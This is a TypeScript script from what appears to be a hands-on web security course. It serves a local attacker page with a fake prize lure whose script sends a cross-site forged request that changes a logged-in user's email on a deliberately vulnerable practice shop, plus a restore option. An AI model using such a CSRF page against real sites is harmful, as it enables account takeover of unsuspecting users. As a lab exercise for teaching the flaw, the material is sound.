// Day 6 · Break it: a page on another site that changes your VibeKart email when you open it.
// Usage: npm run attack:day06-csrf-page            starts the attacker's page on port 4100
//        npm run attack:day06-csrf-page -- --restore  puts the seeded emails back afterwards
import { servePage, start } from "./lib";
import { sql } from "../checks/lib/db";
import { BASE_URL } from "../checks/lib/target";

const SEEDED = ["usera@vibekart.test", "userb@vibekart.test", "checker@vibekart.test"];

async function main() {
  start("Day 6 · Cross-site request forgery (CSRF)");
  if (process.argv.includes("--restore")) {
    for (const [i, email] of SEEDED.entries()) await sql("UPDATE users SET email = $1 WHERE id = $2", [email, [3, 4, 12][i]]);
    console.log("Seeded emails restored.");
    process.exit(0);
  }
  servePage(
    4100,
    `<!doctype html><h1>You won a free phone! 🎉</h1><p>Claiming your prize...</p>
<script>
  // The browser attaches your VibeKart cookie, because localhost:4100 and localhost:3000 count as the same site.
  fetch("${BASE_URL}/api/profile/email", {
    method: "POST", mode: "no-cors", credentials: "include",
    headers: { "content-type": "text/plain" },
    body: JSON.stringify({ email: "pwned@evil.example" })
  }).then(() => document.body.insertAdjacentHTML("beforeend", "<p>Done. Now check your VibeKart profile.</p>"));
</script>`,
    `1. Log in to ${BASE_URL} as usera@vibekart.test in your browser.\n2. Open http://localhost:4100 in the same browser.\n3. Reload your VibeKart profile: the email is now pwned@evil.example.\nAfterwards: npm run attack:day06-csrf-page -- --restore`,
  );
}

main();
